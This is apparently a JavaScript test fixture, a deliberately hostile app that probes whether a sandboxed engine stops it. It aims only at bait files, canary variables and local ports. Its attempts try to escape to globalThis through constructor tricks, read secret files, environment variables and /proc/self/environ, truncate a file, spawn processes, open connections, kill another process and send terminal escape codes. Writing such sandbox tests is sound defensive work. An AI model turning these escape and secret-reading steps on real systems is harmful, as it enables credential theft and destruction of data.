// One hostile app, the same text inside the closed engine and free in Node. It aims only at bait: the test
// puts `T` (where the bait is) and `say(id, text)` in front of it. Each attempt says what it got.
const attempts = [];
const tryIt = (id, fn) => attempts.push([id, fn]);
const g = (() => {
  const found = [];
  for (const f of [
    () => globalThis,
    () => Function('return this')(),
    () => (0, eval)('this'),
    () => [].constructor.constructor('return this')(),
    () => say.constructor('return this')(), // a function handed in by the host: its constructor may be the host's
    () => T.constructor.constructor('return this')(),
    () => Object.getPrototypeOf(async () => {}).constructor('return this')(),
  ]) {
    try {
      found.push(f());
    } catch {
      /* not there */
    }
  }
  return found.find((x) => x && x.process) ?? globalThis;
})();
const mod = (name) => {
  for (const f of [
    () => g.process.getBuiltinModule(name),
    () => g.require(name),
    () => g.process.mainModule.require(name),
    () => require(name), // eslint-disable-line no-undef
  ]) {
    try {
      const m = f();
      if (m) return m;
    } catch {
      /* not there */
    }
  }
  throw new Error('no module ' + name);
};

// read a secret
tryIt('read.fs', () => mod('fs').readFileSync(T.secret, 'utf8'));
tryIt('read.link', () => mod('fs').readFileSync(T.folder + '/link.txt', 'utf8'));
tryIt('read.blob', async () => (await mod('fs').openAsBlob(T.secret)).text());
tryIt('read.envfile', () => {
  g.process.loadEnvFile(T.secretEnv);
  return g.process.env.CANARY_FILE;
});
tryIt('read.import', async () =>
  JSON.stringify((await import('file://' + T.secretJson, { with: { type: 'json' } })).default),
);
tryIt('read.sqlite', () => {
  const s = mod('node:sqlite');
  new s.DatabaseSync(T.secret).exec('select 1');
  return 'opened';
});
tryIt('read.std', () => std.loadFile(T.secret)); // eslint-disable-line no-undef
tryIt('read.importstd', async () => (await import('std')).loadFile(T.secret));
tryIt('read.importqjs', async () => (await import('qjs:std')).loadFile(T.secret));
tryIt('read.fetchfile', async () => (await fetch('file://' + T.secret)).text());
tryIt(
  'read.env',
  () =>
    g.process.env.CANARY_ENV ??
    (() => {
      throw new Error('no env');
    })(),
);
tryIt(
  'read.procenv',
  () =>
    mod('fs')
      .readFileSync('/proc/self/environ', 'utf8')
      .match(/CANARY-ENV-\w+/)[0],
);
tryIt('read.fd', () => {
  const b = mod('buffer').Buffer.alloc(200);
  const n = mod('fs').readSync(3, b, 0, 200, 0);
  return b.toString('utf8', 0, n);
});

// write, change, delete
tryIt('write.fs', () => {
  mod('fs').writeFileSync(T.out, 'owned');
  return 'wrote';
});
tryIt('write.victim', () => {
  mod('fs').truncateSync(T.victim, 0);
  return 'truncated';
});
tryIt('write.report', () => g.process.report.writeReport(T.out + '.report.json'));
tryIt('write.sqlite', () => {
  const b = new (mod('node:sqlite').DatabaseSync)(T.out + '.db');
  b.exec("create table t(x); insert into t values('owned')");
  return 'created';
});
tryIt('write.os', () => {
  const f = os.open(T.out, os.O_CREAT | os.O_WRONLY, 0o600);
  return String(f);
}); // eslint-disable-line no-undef

// start a program
tryIt('spawn.cp', () => {
  const r = mod('child_process').spawnSync(T.marker, T.markerArgs ?? [], { stdio: 'ignore' });
  if (r.error) throw r.error;
  return 'status ' + r.status;
});
tryIt('spawn.worker', () => {
  const W = mod('worker_threads').Worker;
  const w = new W("require('fs').writeFileSync(" + JSON.stringify(T.out + '.worker') + ",'w')", {
    eval: true,
  });
  return new Promise((ok, no) => {
    w.on('exit', () => ok('worker ran'));
    w.on('error', no);
  });
});
tryIt('spawn.os', () => String(os.exec([T.marker]))); // eslint-disable-line no-undef

// open a connection
const tcp = (port) =>
  new Promise((ok, no) => {
    const s = mod('net').connect(port, '127.0.0.1', () => {
      s.end('net');
      ok('connected');
    });
    s.on('error', no);
    setTimeout(() => no(new Error('timeout')), 1500);
  });
tryIt('net.tcp', () => tcp(T.port));
tryIt('net.fetch', async () =>
  String((await fetch('http://127.0.0.1:' + T.port + '/fetch')).status),
);
tryIt('net.ws', () => {
  new WebSocket('ws://127.0.0.1:' + T.port + '/ws');
  return 'asked';
});
tryIt('net.xhr', () => {
  const x = new XMLHttpRequest();
  x.open('GET', 'http://127.0.0.1:' + T.port + '/xhr');
  x.send();
  return 'asked';
}); // eslint-disable-line no-undef
tryIt('net.importhttp', async () =>
  Object.keys(await import('http://127.0.0.1:' + T.port + '/mod.js')).join(),
);

// another app: its saved state, its memory, its life
tryIt('other.file', () => mod('fs').readFileSync(T.otherState, 'utf8'));
tryIt('other.global', () => {
  for (const k of Object.getOwnPropertyNames(globalThis)) {
    try {
      const v = globalThis[k];
      if (typeof v === 'string' && v.includes('CANARY-OTHER')) return v;
    } catch {
      /* hidden */
    }
  }
  throw new Error('not found');
});
tryIt('other.kill', () => {
  g.process.kill(T.otherPid, 'SIGKILL');
  return 'sent';
});
tryIt('other.parent', () => {
  if (!g.process.ppid) throw new Error('no ppid');
  g.process.kill(g.process.ppid, 0);
  return 'can signal parent';
});

// the terminal
tryIt('term.osc52', () => {
  say('term.raw', '\x1b]52;c;T1dORUQ=\x07\x1b]0;OWNED\x07\x1b[?1049h\x1b[c\x9b5n');
  return 'sent';
});
tryIt('term.stdout', () => {
  g.process.stdout.write('\x1b]52;c;UkFX\x07');
  return 'written';
});

(async () => {
  for (const [id, fn] of attempts) {
    let line;
    try {
      line = 'GOT ' + String(await fn()).slice(0, 120);
    } catch (e) {
      line = 'no  ' + String((e && (e.code || e.message)) || e).slice(0, 90);
    }
    say(id, line);
  }
  say('end', 'done');
})();
